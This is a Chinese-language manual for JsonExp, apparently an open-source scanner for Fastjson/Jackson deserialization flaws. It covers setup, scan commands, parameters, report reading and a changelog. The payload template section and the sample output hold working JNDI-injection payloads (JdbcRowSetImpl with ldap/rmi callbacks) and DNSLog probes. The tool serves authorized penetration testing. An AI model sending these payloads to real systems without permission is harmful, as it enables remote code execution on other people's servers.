# JsonExp 项目总结与使用手册

> **作者：** Diger_Young  
> **版本：** 1.4.1（重构版 2026.06.18）  
> **项目地址：** https://github.com/smallfox233/JsonExp

---

## 一、项目概述

JsonExp 是一款专门用于检测 Fastjson / Jackson 反序列化漏洞的命令行工具。通过构造精心设计的 payload 并观察目标响应或外连行为，帮助安全研究人员快速定位存在漏洞的目标。

### 核心能力

- **多版本覆盖**：支持 Fastjson 1.2.24 至 1.2.68 及未知版本的多条利用链
- **多种注入方式**：Body、URL 参数、Header、Cookie 四种注入位置自动识别
- **多种检测模式**：LDAP / RMI / DNSLog / 本地 HTTP 四种回连验证方式
- **智能过滤**：根据用户指定的注入方式自动筛选适用的 payload，避免无效请求
- **批量检测**：支持单目标、多目标文件、原始请求包三种输入方式
- **HTML 报告**：自动生成检测结果报告和 DNSLog 回显报告，支持搜索、过滤、排序

---

## 二、项目结构

```
JsonExp-1.4.1/
|-- JsonExp.py              # 主入口脚本
|-- lib/
|   |-- check/__init__.py   # 漏洞检测核心逻辑
|   |-- format/__init__.py  # Payload 格式化与报告生成
|   |-- fread/__init__.py   # 文件读取（URL列表、Payload模板、请求包）
|   |-- get/__init__.py     # URL 解析与工具函数
|   |-- interactsh/         # Interactsh DNSLog 服务集成
|   |-- local_dnslog/       # 本地 HTTP 反连服务
|-- template/
|   |-- fastjson.txt        # Fastjson 漏洞 payload 模板
|   |-- report.html         # 检测报告 HTML 模板（新版）
|   |-- dnslog.html         # DNSLog 报告 HTML 模板（新版）
|-- result/                 # 检测结果输出目录（自动创建）
|-- pyproject.toml          # uv 包管理配置
|-- requirements.txt        # Python 依赖
|-- Readme.md               # 原版 README
|-- review_fix_plan.md      # 修复计划与审查记录
```

---

## 三、环境准备

### 使用 uv 安装依赖（推荐）

```bash
# 安装 uv（如未安装）
curl -LsSf https://astral.sh/uv/install.sh | sh

# 创建虚拟环境并安装依赖
uv sync
```

### 使用 pip 安装依赖

```bash
pip install -r requirements.txt
```

### 依赖列表

- `requests` — HTTP 请求库
- `pycryptodome` — Interactsh DNSLog 加密通信
- `pyinstaller` — 打包为可执行文件（可选）

---

## 四、使用方法

### 1. 快速检测单个目标

```bash
# 使用 LDAP 服务检测
uv run python JsonExp.py -u http://target.com/api/json -l 你的LDAP服务器:1389

# 使用 RMI 服务检测
uv run python JsonExp.py -u http://target.com/api/json -r 你的RMI服务器:1099

# 使用 DNSLog 检测（需全局代理）
uv run python JsonExp.py -u http://target.com/api/json --dnslog true

# 使用本地 HTTP 服务检测（内网环境）
uv run python JsonExp.py -u http://target.com/api/json --local true -port 8080
```

### 2. 指定注入方式

通过 `-p` 参数指定 payload 注入位置，工具会自动过滤只适用于该位置的 payload：

```bash
# 注入到 Body（默认）
uv run python JsonExp.py -u http://target.com/api/json -l 127.0.0.1:1389

# 注入到 URL 参数（如 ?auth=xxx）
uv run python JsonExp.py -u 'http://target.com/api/json?auth=test' -p auth -l 127.0.0.1:1389

# 注入到 Cookie
uv run python JsonExp.py -u http://target.com/api/json -p Cookie -l 127.0.0.1:1389

# 注入到自定义 Header
uv run python JsonExp.py -u http://target.com/api/json -p 'Header:Authorization' -l 127.0.0.1:1389
```

### 3. 批量检测多个目标

将目标 URL 写入文件，每行一个：

```bash
uv run python JsonExp.py -uf targets.txt -l 127.0.0.1:1389
```

### 4. 使用原始请求包检测

将 Burp Suite 等抓到的请求包保存为 txt 文件：

```bash
uv run python JsonExp.py -req request.txt -l 127.0.0.1:1389
```

### 5. 使用自定义 Payload 模板

```bash
uv run python JsonExp.py -u http://target.com/api/json -f custom_payload.txt -l 127.0.0.1:1389
```

---

## 五、参数说明

| 参数 | 别名 | 作用 | 示例 |
|---|---|---|---|
| `-u` | `--url` | 指定目标 URL | `-u http://www.test.com` |
| `-uf` | `--urlfile` | 指定目标 URL 文件，每行一个 | `-uf url.txt` |
| `-req` | `--request` | 指定原始请求包文件 | `-req request.txt` |
| `-to` | `--timeout` | 请求超时时长（默认 10 秒） | `-to 8` |
| `-f` | `--file` | 指定 payload 模板路径 | `-f payload.txt` |
| `-t` | `--type` | HTTP 请求类型（默认 post） | `-t get` |
| `-l` | `--ldap` | 指定 LDAP 服务地址 | `-l 127.0.0.1:1389` |
| `-r` | `--rmi` | 指定 RMI 服务地址 | `-r 127.0.0.1:1099` |
| `-c` | `--cookie` | 指定 Cookie 值 | `--cookie "name=xxx;sessionid=xxxxx"` |
| `-pro` | `--protocol` | 请求包协议（配合 `-req`，默认 http） | `-pro https` |
| `-proxy` | `--proxy` | 设置代理 | `--proxy http://127.0.0.1:8080` |
| `-dnslog` | `--dnslog` | 使用 Interactsh DNSLog 检测 | `--dnslog true` |
| `-local` | `--local` | 本地 HTTP 反连模式 | `--local true` |
| `-port` | `--port` | 本地 HTTP 服务端口（默认 8080） | `-port 9090` |
| `-p` | `--param` | 指定注入参数名或位置 | `-p auth` / `-p Cookie` / `-p Header:XXX` |

---

## 六、Payload 模板格式

`template/fastjson.txt` 中每行一个 payload，`#` 后为注释，支持注入方式标记：

```json
{"b":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"$type$://$ip$/payload1","autoCommit":true}} #inject:body, Fastjson <=1.2.24
{"@type":"java.net.Inet4Address","val":"$dnslog$"} #inject:body,url,header,cookie DNSlog检测-Fastjson通用
{"@type":"java.net.Inet4Address","val":"$dnslog$"} #inject:url GET参数-检测点
{"@type":"java.net.Inet4Address","val":"$dnslog$"} #inject:cookie Cookie Base64编码-检测点
{"@type":"java.net.Inet4Address","val":"$dnslog$"} #inject:header Authorization Basic-检测点
```

### 标记规则

- `#inject:body` — 仅适用于 Body 注入
- `#inject:body,url,header,cookie` — 适用于所有注入方式
- 未标记 `#inject:` 的 payload 默认兼容所有注入方式（向后兼容）

### 变量说明

- `$type$` — 协议类型（ldap / rmi / http）
- `$ip$` — LDAP / RMI / 本地服务地址
- `$dnslog$` — DNSLog 回连域名

---

## 七、检测结果解读

### 终端输出

```
[+] 注入方式：body，已从 30 个 payload 过滤为 26 个
[+] 测试URL：http://127.0.0.1:8090/api/json
[+] 请求类型：POST

[+] 序号：1
[+] Payload: {"b":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://xxx.127.0.0.1:1389/payload1","autoCommit":true}}
[+] 响应时长：0.08 秒
[+] 状态码：200  响应体大小：4 字节
```

### 相似度分析

检测结束后会显示各 payload 的响应相似度，用于判断是否存在异常响应：

```
[+] 相似度分析（越接近0%越可能是异常响应）：
    序号#1  |  状态码: 200  |  大小: 4B  |  相似度: 100.0%
    序号#2  |  状态码: 500  |  大小: 1200B  |  相似度: 23.5%  <-- 异常
```

### HTML 报告

- `result/目标域名.html` — 完整检测报告（含请求/响应详情）
- `result/目标域名_dnslog.html` — DNSLog 回显记录（如有外连）

报告支持：
- 搜索过滤（Payload / URL）
- HTTP 方法筛选（GET / POST）
- 按相似度排序
- 点击展开请求/响应详情

---

## 八、重要提示

1. **相似度高 ≠ 无漏洞**：目标可能对所有请求都返回 200，需要结合 DNSLog / LDAP / RMI 回连证据综合判断。
2. **JNDI 注入限制**：`--local` 本地 HTTP 模式对 JNDI 链（如 `JdbcRowSetImpl`）无效，因为 JNDI 只支持 `ldap://` / `rmi://` / `dns://`。
3. **DNSLog 需代理**：`--dnslog true` 使用 Interactsh 服务，需要目标机器能访问外网或挂全局代理。
4. **仅用于授权检测**：本工具仅供安全研究和授权渗透测试使用，严禁非法用途。

---

## 九、修复与改进记录（2026.06.18）

### 严重逻辑缺陷修复

- **RMI 模式完全失效**：修复 RMI 分支判断逻辑，`-r` 参数现在可正常工作
- **Payload 显示与实际发送不一致**：统一显示和实际发送的地址格式
- **本地模式 URL 构造错误**：修复本地 HTTP 服务返回的地址格式
- **请求头污染**：检测前对配置进行深拷贝，避免 header 被后续请求继承污染
- **DNSLog 重复记录**：`poll()` 改为只返回新增请求，避免重复写入报告
- **请求包 body 解析错误**：修复多行 body 丢失问题
- **请求头解析不健壮**：支持 `Host:` 有无空格，多冒号头正确分割
- **参数规范化**：修复 `--dnslog false` / `--local false` 反而开启对应模式的 bug

### 报告系统重构

- 重写 `template/report.html` / `template/dnslog.html`，数据以 JSON 内嵌，JS 渲染
- 重构 `lib/format/__init__.py`，移除混乱的字符串拼接和 JS 注入逻辑
- 报告追加逻辑改为写入隐藏数据容器，保持顺序且不再破坏 HTML 结构

### 新增功能

- **按注入方式自动过滤 payload**：`fastjson.txt` 支持 `#inject:body,url,header,cookie` 标记
- **uv 包管理**：添加 `pyproject.toml`、`uv.lock`、`requirements.txt`

### 代码质量改进

- 裸 `except` 逐步替换为具体异常捕获
- 移除未使用的导入和调试代码
- 统一使用 `urllib.parse` 处理 URL
- 修复 HTML/JSON 拼接时的转义问题
